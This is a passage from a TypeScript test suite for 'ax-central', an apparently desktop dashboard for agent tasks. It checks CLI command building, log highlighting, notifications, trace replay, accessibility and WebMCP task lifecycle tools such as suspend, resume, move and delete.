          stderr: "",
        };
      }
      if (req.args?.[2] === "save-dvr-trace") {
        savedPath = req.args[4] ?? "";
        return { status: 0, stdout: "", stderr: "" };
      }
      return origRun(req);
    };
    try {
      store.set({ context: "local", atespace: "default" });
      await store.refresh(true);
      const topo = document.createElement("ax-topology");
      document.body.append(topo);
      await new Promise((r) => setTimeout(r, 30));
      await (topo as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;

      const tRoot = topo.shadowRoot!;
      const optgroups = [...tRoot.querySelectorAll("optgroup")].map((g) =>
        g.getAttribute("label"),
      );
      expect(optgroups).toEqual([
        "Live (local · default)",
        "Saved Traces (local · default)",
        "Offline Sample Library (ax-experiments/viz/traces)",
      ]);

      const saveRes = await store.saveDVRSession("smoke-run");
      expect(saveRes.ok).toBe(true);
      expect(savedPath).toContain("/.ax/traces/local/default/smoke-run.jsonl");

      // Verify Models table, clickable workspace task pill, and local validation-only Gateway badge in <ax-overview>
      const overview = document.createElement("ax-overview");
      document.body.append(overview);
      await (overview as unknown as { updateComplete: Promise<boolean> })
        .updateComplete;
      const oRoot = overview.shadowRoot!;
      const oText = (oRoot.textContent ?? "").replace(/\s+/g, " ");
      expect(oText).toContain("Validation-only on substrate-local");
      expect(oRoot.querySelector('table[aria-label="Models"]')).not.toBeNull();
      expect(oText).toContain("default-model");
      const refPill = oRoot.querySelector<HTMLButtonElement>(".task-ref-pill");
      expect(refPill).not.toBeNull();
      refPill!.click();
      expect(store.state.selectedTaskID).toBe("default/gemini-a1b2c3");
    } finally {
      window.studio.run = origRun;
    }
  });

  it("builds copy-ready ax CLI commands (ax-central-4hp) and correlates Map replay nodes with Workspace Snapshots inline (ax-central-mg3)", async () => {
    const localCmds = buildTaskCLICommands(
      { name: "triage-1", phase: "running" },
      ["--server", "localhost:8090", "-a", "default"],
      { ATENET_ROUTER_ADDR: "127.0.0.1:50051" },
    );
    expect(localCmds.map((c) => c.command)).toEqual([
      "ATENET_ROUTER_ADDR=127.0.0.1:50051 ax --server localhost:8090 -a default ssh triage-1",
      "ax --server localhost:8090 -a default describe task triage-1",
      "ax --server localhost:8090 -a default suspend task triage-1",
    ]);
    const suspendedCmds = buildTaskCLICommands(
      { name: "triage-1", phase: "suspended" },
      ["--context", "kind-ax-local", "-a", "team-a"],
      { KUBECONFIG: "/tmp/kc.yaml" },
    );
    expect(suspendedCmds[2]?.command).toBe(
      "KUBECONFIG=/tmp/kc.yaml ax --context kind-ax-local -a team-a resume task triage-1",
    );

    // Snapshot pointer round-trip in saved DVR JSONL + matchSnapshotForTask
    const snapPtr = {
      name: "dgem-mcp-triage",
      atespace: "default",
      path: "/tmp/snapshots/default/dgem-mcp-triage.tar.gz",
      sizeBytes: 2048,
      updatedAt: "2026-11-29 10:00:00",
    };
    const jsonl = serializeDVRFramesToJSONL(
      [
        {
          date: 1700000000000,
          label: "10:00:00",
          note: "Completed triage",
          tasks: [
            {
              id: "default/dgem-mcp-triage",
              name: "dgem-mcp-triage",
              atespace: "default",
              phase: "suspended",
              age: "5m",
            },
          ],
          workspaces: [],
          details: {},
        },
      ],
      {
        context: "local",
        atespace: "default",
        backend: "substrate-local:apple",
        recorded_at: "2026-11-29T10:00:00Z",
        snapshots: { "dgem-mcp-triage": snapPtr },
      },
    );
    const parsedFrames = parseTraceJSONLToFrames(jsonl);
    expect(parsedFrames).toHaveLength(1);
    const matched = matchSnapshotForTask(
      parsedFrames[0]!.tasks[0]!,
      [],
      parsedFrames[0]!.snapshots,
    );
    expect(matched?.path).toBe(snapPtr.path);

    // Render <ax-task-inspector> on a historical/deleted trace replay node with correlated snapshot
    const origRun = window.studio.run;
    window.studio.run = async (req) => {
      if (req.program === "python3") {
        return {
          status: 0,
          stdout: JSON.stringify({
            files: ["REPORT.md", "notes.txt"],
            previews: { "REPORT.md": "# Post-mortem findings\nAll clear.\n" },
          }),
          stderr: "",
        };
      }
      return origRun(req);
    };
    try {
      document.documentElement.dataset.theme = "light";
      store.set({ context: "local", atespace: "default" });
      const insp = document.createElement(
        "ax-task-inspector",
      ) as HTMLElement & {
        task: unknown;
        replaySnapshot: unknown;
        isReplay: boolean;
        updateComplete: Promise<boolean>;
      };
      insp.task = parsedFrames[0]!.tasks[0]!;
      insp.replaySnapshot = snapPtr;
      insp.isReplay = true;
      document.body.append(insp);
      await insp.updateComplete;

      const root = insp.shadowRoot!;
      expect(
        root.querySelector('button[aria-label="Copy ax ssh command"]'),
      ).not.toBeNull();
      expect(
        root.querySelector('button[aria-label="Copy ax describe command"]'),
      ).not.toBeNull();
      expect(
        root.querySelector('button[aria-label="Copy ax resume command"]'),
      ).not.toBeNull();
      expect(root.textContent).toContain("Workspace Snapshot");
      expect(root.textContent).toContain("dgem-mcp-triage.tar.gz");

      const inspectFilesBtn = [...root.querySelectorAll("button")].find((b) =>
        b.textContent?.includes("Inspect Files"),
      );
      expect(inspectFilesBtn).toBeDefined();
      inspectFilesBtn!.click();
      await new Promise((r) => setTimeout(r, 30));
      await insp.updateComplete;

      expect(root.textContent).toContain("REPORT.md");
      expect(root.textContent).toContain("Post-mortem findings");

      const inner = root.querySelector(".inspector-inner") as HTMLElement;
      inner.style.animation = "none";
      inner.style.opacity = "1";
      const axeRes = await axe.run(document.body, {
        runOnly: ["wcag2a", "wcag2aa", "wcag21a", "wcag21aa"],
      });
      expect(axeRes.violations).toEqual([]);
    } finally {
      window.studio.run = origRun;
    }
  });

  it("classifies/highlights log errors & exit markers and fires deduped opt-in desktop notifications (ax-central-6n3)", async () => {
    expect(classifyLogLine("container exited with code 137 (OOMKilled)")).toBe(
      "exit",
    );
    expect(classifyLogLine("time=... level=ERROR msg=boom")).toBe("error");
    expect(classifyLogLine("Traceback (most recent call last):")).toBe("error");
    expect(classifyLogLine("[AGY-HITL-REQUIRED] --id req-99")).toBe("warn");
    expect(classifyLogLine("Server listening on :80")).toBeNull();

    // Verify opt-in & deduplication behavior of store.notifyEvent
    const fired: { title: string; body?: string }[] = [];
    const origNotification = window.Notification;
    class FakeNotification {
      static permission: NotificationPermission = "granted";
      onclick: (() => void) | null = null;
      constructor(title: string, opts?: NotificationOptions) {
        fired.push({ title, body: opts?.body });
      }
    }
    Object.defineProperty(window, "Notification", {
      value: FakeNotification,
      configurable: true,
    });
    try {
      store.updateSettings({ desktopNotifications: false });
      expect(
        store.notifyEvent("test:disabled", "Should not fire", "nope"),
      ).toBe(false);
      expect(fired).toHaveLength(0);

      store.updateSettings({ desktopNotifications: true });
      expect(
        store.notifyEvent("crash:local:default/t1", "Task crashed: t1", "boom"),
      ).toBe(true);
      // Second call with the same dedupe key must not spam
      expect(
        store.notifyEvent("crash:local:default/t1", "Task crashed: t1", "boom"),
      ).toBe(false);
      expect(fired).toHaveLength(1);

      // Verify <ax-task-logs> renders highlighted error/exit/warn lines and passes WCAG
      document.documentElement.dataset.theme = "light";
      const logsEl = document.createElement("ax-task-logs") as HTMLElement & {
        task: unknown;
        lines: unknown[];
        updateComplete: Promise<boolean>;
      };
      logsEl.task = {
        id: "default/t1",
        name: "t1",
        atespace: "default",
        phase: "failed",
        age: "1m",
      };
      document.body.append(logsEl);
      await logsEl.updateComplete;
      (
        logsEl as unknown as {
          lines: {
            id: number;
            time: string;
            text: string;
            source: string;
            runner: boolean;
            severity: string | null;
          }[];
        }
      ).lines = [
        {
          id: 1,
          time: "12:00:00",
          text: "Booting agent",
          source: "guest",
          runner: false,
          severity: null,
        },
        {
          id: 2,
          time: "12:00:01",
          text: "WARN retrying request",
          source: "guest",
          runner: false,
          severity: "warn",
        },
        {
          id: 3,
          time: "12:00:02",
          text: "ERROR connection refused",
          source: "guest",
          runner: false,
          severity: "error",
        },
        {
          id: 4,
          time: "12:00:03",
          text: "process exited with code 137",
          source: "guest",
          runner: false,
          severity: "exit",
        },
      ];
      await logsEl.updateComplete;

      const root = logsEl.shadowRoot!;
      expect(root.querySelector(".log-error")).not.toBeNull();
      expect(root.querySelector(".log-exit")).not.toBeNull();
      expect(root.querySelector(".log-warn")).not.toBeNull();
      const errToggle =
        root.querySelector<HTMLButtonElement>(".log-err-toggle");
      expect((errToggle?.textContent ?? "").replace(/\s+/g, " ")).toContain(
        "2 errors",
      );
      errToggle!.click();
      await logsEl.updateComplete;
      expect(root.querySelectorAll(".task-log-line")).toHaveLength(2);

      const axeRes = await axe.run(document.body, {
        runOnly: ["wcag2a", "wcag2aa", "wcag21a", "wcag21aa"],
      });
      expect(axeRes.violations).toEqual([]);
    } finally {
      store.updateSettings({ desktopNotifications: false });
      Object.defineProperty(window, "Notification", {
        value: origNotification,
        configurable: true,
      });
    }
  });

  it("walks through the full E2E debian:12 flow on local (ate-local): Clusters -> Deploy -> Activity -> Logs -> Map -> Terminal -> WebMCP", async () => {
    const el = document.createElement("ax-central") as AxCentral;
    document.body.append(el);
    await el.ready;
    await el.updateComplete;
    const sig = new AbortController().signal;

    // 1. Clusters: verify Open Activity button is enabled even when current === true (ax-central-ajh)
    store.setSection("clusters");
    await el.updateComplete;
    const clustersEl = el.shadowRoot!.querySelector("ax-clusters")!;
    await clusters.init();
    await (clustersEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const openActivityBtn = [
      ...clustersEl.shadowRoot!.querySelectorAll<HTMLButtonElement>(
        ".cluster-actions button",
      ),
    ].find((b) => b.textContent?.includes("Open Activity"))!;
    expect(openActivityBtn).not.toBeUndefined();
    expect(openActivityBtn.disabled).toBe(false);

    // Verify non-Kind kubeconfig clusters (orbstack, GKE) are discovered even when tools.kind is false (ax-central-00k.1)
    clusters.set({
      tools: { ...clusters.state.tools, kind: false, kubectl: true },
    });
    await clusters.refresh();
    expect(clusters.state.clusters.map((c) => c.context)).toContain("orbstack");
    expect(clusters.state.clusters.map((c) => c.name)).toContain("ax-prod");
    expect(
      clusters.state.clusters.find((c) => c.context === "orbstack")?.isKind,
    ).toBe(false);

    // Verify Apple Container card uses concise "Restart" verb and flex-wrap (ax-central-x6z)
    const restartBtn = [
      ...clustersEl.shadowRoot!.querySelectorAll<HTMLButtonElement>(
        ".cluster-actions button",
      ),
    ].find((b) => b.textContent?.trim() === "Restart")!;
    expect(restartBtn).not.toBeUndefined();
    expect(
      getComputedStyle(
        clustersEl.shadowRoot!.querySelector(".cluster-actions")!,
      ).flexWrap,
    ).toBe("wrap");

    // Verify Clusters Output console lines have zero Prettier template whitespace (ax-central-9g0)
    await clusters.localStackUp();
    await new Promise((r) => requestAnimationFrame(r));
    await (clustersEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const consoleLines = [
      ...clustersEl.shadowRoot!.querySelectorAll(".console-line"),
    ].map((n) => n.textContent);
    expect(consoleLines).toEqual([
      "▶ Start Apple Container stack (substrate-local)",
      "==> Completed stream command",
      "✓ Start Apple Container stack (substrate-local) done",
    ]);

    // Verify (substrate-local) card label & click-to-focus without leaving Clusters (ax-central-xdk)
    const cards = [
      ...clustersEl.shadowRoot!.querySelectorAll<HTMLElement>(".cluster-card"),
    ];
    const appleCard = cards.find((card) =>
      card.textContent?.includes("Apple Container (substrate-local)"),
    )!;
    const orbCard = cards.find((card) =>
      card.textContent?.includes("orbstack"),
    )!;
    expect(appleCard).toBeDefined();
    expect(orbCard).toBeDefined();
    orbCard.querySelector<HTMLElement>(".cluster-title")!.click();
    await new Promise((r) => setTimeout(r, 10));
    expect(store.state.context).toBe("orbstack");
    expect(store.state.section).toBe("clusters");
    // Clicking an inner button must not switch cluster focus.
    appleCard.querySelector<HTMLButtonElement>(".term-btn")!.click();
    expect(store.state.context).toBe("orbstack");
    // Clicking the card header switches focus back to local in place.
    appleCard.querySelector<HTMLElement>(".cluster-title")!.click();
    await new Promise((r) => setTimeout(r, 10));
    expect(store.state.context).toBe("local");
    expect(store.state.section).toBe("clusters");

    openActivityBtn.click();
    expect(store.state.context).toBe("local");
    expect(store.state.section).toBe("overview");

    // 2. Deploy: load plain ate-local debian:12 template, verify Command caption & Create confirmation state (ax-central-9fm)
    await el.host.call("load_template", { template: "ate-local" }, sig);
    expect(store.state.section).toBe("designer");
    expect(designer.draft.image).toBe("debian:12");
    designer.set({
      workspaceMode: "existing",
      existingWorkspace: "humanize-gemini",
    });
    await el.updateComplete;
    const designerEl = el.shadowRoot!.querySelector("ax-designer")!;
    await (designerEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    expect(designerEl.shadowRoot!.textContent).toContain(
      "Overrides the container entrypoint (spec.commands argv).",
    );

    const createBtn = [
      ...designerEl.shadowRoot!.querySelectorAll<HTMLButtonElement>(
        ".designer-head button.primary",
      ),
    ][0]!;
    createBtn.click();
    await new Promise((r) => setTimeout(r, 30));
    await (designerEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    expect(createBtn.disabled).toBe(true);
    expect(createBtn.textContent?.trim()).toBe("Created");
    expect(
      designerEl.shadowRoot!.querySelector(".foot-result.ok"),
    ).not.toBeNull();
    const resumeOpenBtn = [
      ...designerEl.shadowRoot!.querySelectorAll<HTMLButtonElement>(
        ".designer-head button",
      ),
    ].find((b) => b.textContent?.includes("Resume & Open in Activity"));
    expect(resumeOpenBtn).not.toBeUndefined();

    // 3. Activity & Logs: select task on local context and verify <ax-task-logs> lines have zero Prettier whitespace (ax-central-9g0)
    store.setSection("overview");
    await el.host.call("select_task", { name: "gemini-a1b2c3" }, sig);
    await el.updateComplete;
    await new Promise((r) => setTimeout(r, 80));
    await el.updateComplete;

    const overviewEl = el.shadowRoot!.querySelector("ax-overview")!;
    const inspectorEl =
      overviewEl.shadowRoot!.querySelector("ax-task-inspector")!;
    const logsEl = inspectorEl.shadowRoot!.querySelector("ax-task-logs")!;
    expect(logsEl).not.toBeNull();
    await (logsEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const taskLogLines = [
      ...logsEl.shadowRoot!.querySelectorAll(".task-log-line"),
    ].map((n) => n.textContent);
    expect(taskLogLines).toContain("Linux aarch64");

    // Verify <ax-task-inspector> expandable width toggle & localStorage persistence (ax-central-bg5)
    const asideEl = inspectorEl.shadowRoot!.querySelector<HTMLElement>(
      "aside.inspector.open",
    )!;
    expect(asideEl.getAttribute("style")).toContain("--inspector-w:380px");
    const expandBtn = inspectorEl.shadowRoot!.querySelector<HTMLButtonElement>(
      'button[aria-label="Expand inspector width"]',
    )!;
    expect(expandBtn).not.toBeNull();
    expandBtn.click();
    await (inspectorEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    expect(asideEl.getAttribute("style")).not.toContain("--inspector-w:380px");
    expect(
      Number(localStorage.getItem("ax-central.inspector.width")),
    ).toBeGreaterThan(380);
    const restoreBtn = inspectorEl.shadowRoot!.querySelector<HTMLButtonElement>(
      'button[aria-label="Restore inspector width"]',
    )!;
    expect(restoreBtn).not.toBeNull();
    restoreBtn.click();
    await (inspectorEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    expect(asideEl.getAttribute("style")).toContain("--inspector-w:380px");

    // Verify Genkit OTel span & trace pill parsing in <ax-task-logs>
    const tracePill =
      logsEl.shadowRoot!.querySelector<HTMLButtonElement>(".trace-pill")!;
    expect(tracePill).not.toBeNull();
    tracePill.click();
    await (logsEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    expect(logsEl.shadowRoot!.querySelector(".waterfall")).not.toBeNull();
    expect(logsEl.shadowRoot!.querySelector(".wf-name")?.textContent).toContain(
      "triage_agent",
    );

    // Verify inline HITL Approve button in <ax-task-logs> (ax-central-f90.2)
    const hitlApproveBtn = logsEl.shadowRoot!.querySelector<HTMLButtonElement>(
      'button[aria-label="Approve HITL req-01"]',
    )!;
    expect(hitlApproveBtn).not.toBeNull();
    hitlApproveBtn.click();
    await new Promise((r) => setTimeout(r, 30));
    await (logsEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    expect(
      logsEl.shadowRoot!.querySelector(".hitl-banner")?.textContent,
    ).toContain("allowed");

    // Verify Image Registry Catalog & @sha256: Digest Resolver WebMCP tools (ax-central-f90.3)
    const regList = await el.host.call("list_image_registries", {}, sig);
    expect(regList.count).toBeGreaterThanOrEqual(2);
    const savedReg = await el.host.call(
      "save_image_registry",
      {
        prefix: "us-central1-docker.pkg.dev/demo-proj/ax-images",
        title: "Demo Artifact Registry",
        images: [
          {
            name: "custom-agent",
            digest:
              "sha256:1111222233334444555566667777888899990000aaaabbbbccccddddeeeeffff",
          },
        ],
      },
      sig,
    );
    expect(savedReg.count).toBeGreaterThanOrEqual(3);
    const resolvedDig = await el.host.call(
      "resolve_image_digest",
      {
        image: "ghcr.io/ghchinoy/ax-images/dgem-agent:latest",
        update_draft: true,
      },
      sig,
    );
    expect(resolvedDig.digest).toContain("sha256:e77bf4499b3548abaa4801a4");
    expect(designer.draft.image).toContain(
      "ghcr.io/ghchinoy/ax-images/dgem-agent@sha256:e77bf4499b3548abaa4801a4",
    );
    await el.host.call(
      "remove_image_registry",
      { id: "us-central1-docker.pkg.dev/demo-proj/ax-images" },
      sig,
    );

    // Verify Running -> Suspended scale-to-zero transition preserves log lines & deduplicates re-read lines (ax-central-dt0.2)
    store.set({
      tasks: store.state.tasks.map((t) =>
        t.name === "gemini-a1b2c3"
          ? { ...t, phase: "suspended", workerIP: undefined }
          : t,
      ),
    });
    await el.updateComplete;
    await new Promise((r) => setTimeout(r, 80));
    await (logsEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const preservedLines = [
      ...logsEl.shadowRoot!.querySelectorAll(".task-log-line"),
    ].map((n) => n.textContent);
    expect(preservedLines.filter((l) => l === "Linux aarch64")).toHaveLength(1);
    expect(logsEl.shadowRoot!.querySelector(".waterfall")).not.toBeNull();
    // Restore gemini-a1b2c3 to running for subsequent steps
    store.set({
      tasks: store.state.tasks.map((t) =>
        t.name === "gemini-a1b2c3"
          ? { ...t, phase: "running", workerIP: "10.244.0.12" }
          : t,
      ),
    });

    // Verify delta-cached fetchDetails() skips redundant get task / get workspace calls on steady-state poll (ax-central-dt0.1)
    await store.refresh(true);
    let detailFetchCount = 0;
    const baseRun = window.studio.run;
    window.studio.run = async (req) => {
      if (
        req.args.includes("get") &&
        (req.args.includes("task") || req.args.includes("workspace"))
      ) {
        detailFetchCount++;
      }
      return baseRun(req);
    };
    store.set({ selectedTaskID: null });
    await store.refresh(false);
    expect(detailFetchCount).toBe(0);
    window.studio.run = baseRun;

    const parsedFields = parseSlogFields(
      'time=2026-11-07T00:00:00Z level=INFO msg="genkit otel span" agent=coder_agent span="read_file" duration_ms=14.2',
    );
    expect(parsedFields.msg).toBe("genkit otel span");
    expect(parsedFields.agent).toBe("coder_agent");
    expect(parsedFields.span).toBe("read_file");

    const jaegerSpans = parseJaegerTraceJSON(
      JSON.stringify({
        result: {
          resourceSpans: [
            {
              resource: {
                attributes: [
                  { key: "service.name", value: { stringValue: "ateapi" } },
                ],
              },
              scopeSpans: [
                {
                  spans: [
                    {
                      traceId: "4ff8c58f13d6b4dff65b657638b245bb",
                      spanId: "7556ad21e32ec61e",
                      name: "substrate.ateapi.v1.Control/ResumeActor",
                      startTimeUnixNano: "1794022923186000000",
                      endTimeUnixNano: "1794022923522000000",
                    },
                  ],
                },
              ],
            },
          ],
        },
      }),
      "4ff8c58f13d6b4dff65b657638b245bb",
    );
    expect(jaegerSpans).toHaveLength(1);
    expect(jaegerSpans[0]?.service).toBe("ateapi");
    expect(jaegerSpans[0]?.durationMs).toBeCloseTo(336, 0);

    // Verify Resume All (N) and Suspend All (N) bulk action buttons in Activity (ax-central-4dd)
    store.set({
      tasks: [
        ...store.state.tasks,
        {
          id: "default/shell-task-02",
          name: "shell-task-02",
          atespace: "default",
          phase: "suspended",
          age: "1m",
        },
        {
          id: "default/gemini-running-2",
          name: "gemini-running-2",
          atespace: "default",
          phase: "running",
          age: "1m",
        },
      ],
    });
    await (overviewEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const bulkBtns = [
      ...overviewEl.shadowRoot!.querySelectorAll<HTMLButtonElement>(
        "#task-board button",
      ),
    ].map((b) => b.textContent?.trim());
    expect(bulkBtns).toContain("Resume All (2)");
    expect(bulkBtns).toContain("Suspend All (2)");
    await store.resumeAll();
    expect(store.state.activity[0]?.title).toBe("Resume 2 tasks");

    // Verify "This session" sparkline renders SVG-namespaced paths when history >= 2 (ax-central-oc8)
    await store.refresh(true);
    await (overviewEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const sparkPath = overviewEl.shadowRoot!.querySelector(
      ".digest-spark svg path",
    );
    expect(sparkPath).not.toBeNull();
    expect(sparkPath?.namespaceURI).toBe("http://www.w3.org/2000/svg");

    // Verify Post-Mortem Workspace Snapshots (.ax-local/snapshots) table & modal in Activity (ax-central-5rr.2)
    expect(store.state.snapshots).toHaveLength(1);
    expect(store.state.snapshots[0]?.name).toBe("dgem-mcp-triage");
    const inspectSnapBtn =
      overviewEl.shadowRoot!.querySelector<HTMLButtonElement>(
        'button[aria-label="Inspect snapshot dgem-mcp-triage"]',
      );
    expect(inspectSnapBtn).not.toBeNull();
    inspectSnapBtn?.click();
    await new Promise((r) => setTimeout(r, 40));
    await (overviewEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const snapModal = overviewEl.shadowRoot!.querySelector(".snap-modal")!;
    expect(snapModal).not.toBeNull();
    expect(snapModal.textContent).toContain("TRIAGE_DECISION.md");
    expect(snapModal.textContent).toContain("Approved zero-jitter guard fix");
    overviewEl
      .shadowRoot!.querySelector<HTMLButtonElement>(
        'button[aria-label="Close snapshot inspector"]',
      )
      ?.click();
    await (overviewEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;

    // 4. Map: verify topology graph renders Workspace -> Task edge and AX_TARGETS router -> specialist edges (ax-central-a5z, ax-central-97s)
    const routerDetail = parseTaskYAML(
      'apiVersion: ax.io/v1alpha1\nkind: Task\nmetadata:\n  name: dgem-router\nspec:\n  env:\n    - name: AX_TARGETS\n      value: "gemini-a1b2c3,shell-task-01"\n',
    );
    expect(routerDetail.targets).toEqual(["gemini-a1b2c3", "shell-task-01"]);
    store.set({
      tasks: [
        ...store.state.tasks,
        {
          id: "default/dgem-router",
          name: "dgem-router",
          atespace: "default",
          phase: "running",
          age: "1m",
        },
      ],
      details: {
        ...store.state.details,
        "default/dgem-router": routerDetail,
      },
    });
    store.setSection("topology");
    await el.updateComplete;
    const topoEl = el.shadowRoot!.querySelector("ax-topology")!;
    await (topoEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    expect(
      topoEl.shadowRoot!.querySelectorAll(".topo-node").length,
    ).toBeGreaterThanOrEqual(4);
    expect(
      topoEl.shadowRoot!.querySelectorAll(".topo-edge").length,
    ).toBeGreaterThanOrEqual(4);

    // Verify Map Session DVR & .jsonl Swarm Trace Replay scrubber (ax-central-5rr.1)
    const dvrBar = topoEl.shadowRoot!.querySelector(".topo-dvr")!;
    expect(dvrBar).not.toBeNull();
    const traceFrames = parseTraceJSONLToFrames(
      [
        '{"t":100.0,"src":"recipe","kind":"node.add","id":"dgem-router","role":"coordinator"}',
        '{"t":100.2,"src":"recipe","kind":"node.add","id":"specialist-billing","role":"worker"}',
        '{"t":102.0,"src":"recipe","kind":"edge.msg","from":"dgem-router","to":"specialist-billing","label":"A2A dispatch"}',
        '{"t":106.0,"src":"recipe","kind":"edge.msg","from":"specialist-billing","to":"dgem-router","label":"A2A reply"}',
      ].join("\n"),
    );
    expect(traceFrames).toHaveLength(4);
    expect(
      traceFrames[2]?.tasks.find((t) => t.name === "specialist-billing")?.phase,
    ).toBe("running");
    expect(
      traceFrames[3]?.tasks.find((t) => t.name === "specialist-billing")?.phase,
    ).toBe("suspended");
    expect(traceFrames[2]?.details["default/dgem-router"]?.targets).toContain(
      "specialist-billing",
    );

    // 5. Terminal: open ax ssh session tab for running task & verify Open in Ghostty flags (ax-central-s83, ax-central-77l)
    const runningTask = store.state.tasks[0]!;
    store.openTerminal(runningTask);
    await el.updateComplete;
    expect(store.state.section).toBe("terminal");
    expect(store.state.terminalTabs).toHaveLength(1);
    expect(store.state.terminalTabs[0]!.scope).toEqual([
      "--server",
      "localhost:8090",
      "-a",
      "default",
    ]);
    expect(store.scopeFor("local-podman", "default")).toEqual([
      "--server",
      "localhost:8091",
      "-a",
      "default",
    ]);
    const termView = el.shadowRoot!.querySelector("ax-terminal")!;
    await (termView as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    const sessEl = termView.shadowRoot!.querySelector("ax-terminal-session")!;
    expect(sessEl).not.toBeNull();
    await (sessEl as unknown as { updateComplete: Promise<boolean> })
      .updateComplete;
    let ghosttyArgs: string[] = [];
    const prevRunForGhostty = window.studio.run;
    window.studio.run = async (req) => {
      if (req.program.includes("Ghostty")) {
        ghosttyArgs = req.args;
        return { status: 0, stdout: "", stderr: "" };
      }
      return prevRunForGhostty(req);
    };
    const ghosttyBtn = [
      ...sessEl.shadowRoot!.querySelectorAll<HTMLButtonElement>("button"),
    ].find((b) => b.textContent?.includes("Open in Ghostty"))!;
    expect(ghosttyBtn).not.toBeUndefined();
    ghosttyBtn.click();
    expect(ghosttyArgs).toContain("--window-save-state=never");
    expect(ghosttyArgs).toContain("--quit-after-last-window-closed=true");
    window.studio.run = prevRunForGhostty;

    // 6. WebMCP task lifecycle actions (suspend -> resume -> move -> delete) + context persistence & showTask
    store.setScope({ context: "kind-ax" });
    expect(localStorage.getItem("ax-central.context")).toBe("kind-ax");
    store.set({ context: "" });
    await store.loadContexts();
    expect(store.state.context).toBe("kind-ax");
    store.setScope({ context: "local", atespace: "default" });
    await store.refresh(true);

    store.showTask("shell-task-01");
    expect(store.state.selectedTaskID).toBe("default/shell-task-01");
    expect(store.state.section).toBe("overview");

    let pipedFrom: string[] = [];
    let pipedTo: string[] = [];
    const origRun = window.studio.run;
    window.studio.run = async (req) => {
      if (
        req.args.includes("-a") &&
        req.args[req.args.indexOf("-a") + 1] === "staging" &&
        req.args.includes("get") &&
        req.args.includes("task")
      ) {
        if (pipedFrom.length === 0 && !req.stdin) {
          // First check before apply returns not found; after apply returns Running/Suspended
        }
      }
      return origRun(req);
    };
    let destTaskCreated = false;
    let destTaskSuspended = false;
    window.studio.run = async (req) => {
      const atesIdx = req.args.indexOf("-a");
      const ates = atesIdx >= 0 ? req.args[atesIdx + 1] : "default";
      if (ates === "staging") {
        if (req.args.includes("apply")) {
          destTaskCreated = true;
          return {
            status: 0,
            stdout: "task/gemini-a1b2c3 created\n",
            stderr: "",
          };
        }
        if (req.args.includes("suspend")) {
          destTaskSuspended = true;
          return { status: 0, stdout: "suspended\n", stderr: "" };
        }
        if (req.args.includes("resume")) {
          destTaskSuspended = false;
          return { status: 0, stdout: "resumed\n", stderr: "" };
        }
        if (req.args.includes("get") && req.args.includes("task")) {
          if (!destTaskCreated) {
            return { status: 1, stdout: "", stderr: "not found" };
          }
          return {
            status: 0,
            stdout: `apiVersion: ax.io/v1alpha1\nkind: Task\nmetadata:\n  name: gemini-a1b2c3\nstatus:\n  phase: ${destTaskSuspended ? "Suspended" : "Running"}\n`,
            stderr: "",
          };
        }
      }
      return origRun(req);
    };
    window.studio.pipe = async (req) => {
      pipedFrom = req.from;
      pipedTo = req.to;
      return { status: 0, stdout: "", stderr: "" };
    };

    const moved = await el.host.call(
      "move_task",
      {
        name: "gemini-a1b2c3",
        target_context: "local",
        target_atespace: "staging",
        delete_original: false,
      },
      sig,
    );
    expect(moved.ok).toBe(true);
    expect(moved.target_atespace).toBe("staging");
    expect(pipedFrom).toContain("tar");
    expect(pipedTo).toContain(
      'chmod -R u+w "$1" 2>/dev/null || true; exec tar xf - -C "$1"',
    );

    // Re-running move_task with overwrite_existing: true replaces the existing task in staging (ax-central-ggb)
    const movedReplace = await el.host.call(
      "move_task",
      {
        name: "gemini-a1b2c3",
        target_context: "local",
        target_atespace: "staging",
        delete_original: false,
        overwrite_existing: true,
      },
      sig,
    );
    expect(movedReplace.ok).toBe(true);

    // Verify prompt_agent (Wake-on-Prompt) and run_hero_demo (5/5 scoreboard) WebMCP tools (ax-central-60o, ax-central-ybr.2)
    const prompted = await el.host.call(
      "prompt_agent",
      {
        name: "shell-task-01",
        prompt: "What function did you add?",
        context_id: "hero-demo-session",
        wake_if_suspended: true,
        suspend_after: false,
      },
      sig,
    );
    expect(prompted.ok).toBe(true);
    expect(prompted.reply).toContain("What function did you add?");
    expect(prompted.trace_id).toBe("4ff8c58f13d6b4dff65b657638b245bb");

    const heroRes = await el.host.call(
      "run_hero_demo",
      { attach: true, keep_stack: true },
      sig,
    );
    expect(heroRes.ok).toBe(true);
    expect(heroRes.passed).toBe(5);
    expect(heroRes.total).toBe(5);

    const susp = await el.host.call(
      "suspend_task",
      { name: "gemini-a1b2c3" },
      sig,
    );
    expect(susp.ok).toBe(true);
    const res = await el.host.call(
      "resume_task",
      { name: "gemini-a1b2c3" },
      sig,
    );
    expect(res.ok).toBe(true);
    const del = await el.host.call(
      "delete_task",
      { name: "gemini-a1b2c3" },
      sig,
    );
    expect(del.ok).toBe(true);
  });

  it("supports native document.modelContext (WebMCP mode) registration and execution", async () => {
    const registered = new Map<
      string,
      {
        tool: RegisteredTool & {
          execute: (
            input: Record<string, unknown> | string,
            options?: { signal?: AbortSignal },
          ) => Promise<unknown>;
        };
      }
    >();
    const fakeMc: ModelContextLike = Object.assign(new EventTarget(), {
      registerTool(
        tool: RegisteredTool & {
          execute: (
            input: Record<string, unknown> | string,
            options?: { signal?: AbortSignal },
          ) => Promise<unknown>;
        },
        options?: { signal?: AbortSignal },
      ) {
        registered.set(tool.name, { tool });
        options?.signal?.addEventListener("abort", () =>
          registered.delete(tool.name),
        );
      },
      async getTools(): Promise<RegisteredTool[]> {
        return [...registered.values()].map((r) => ({
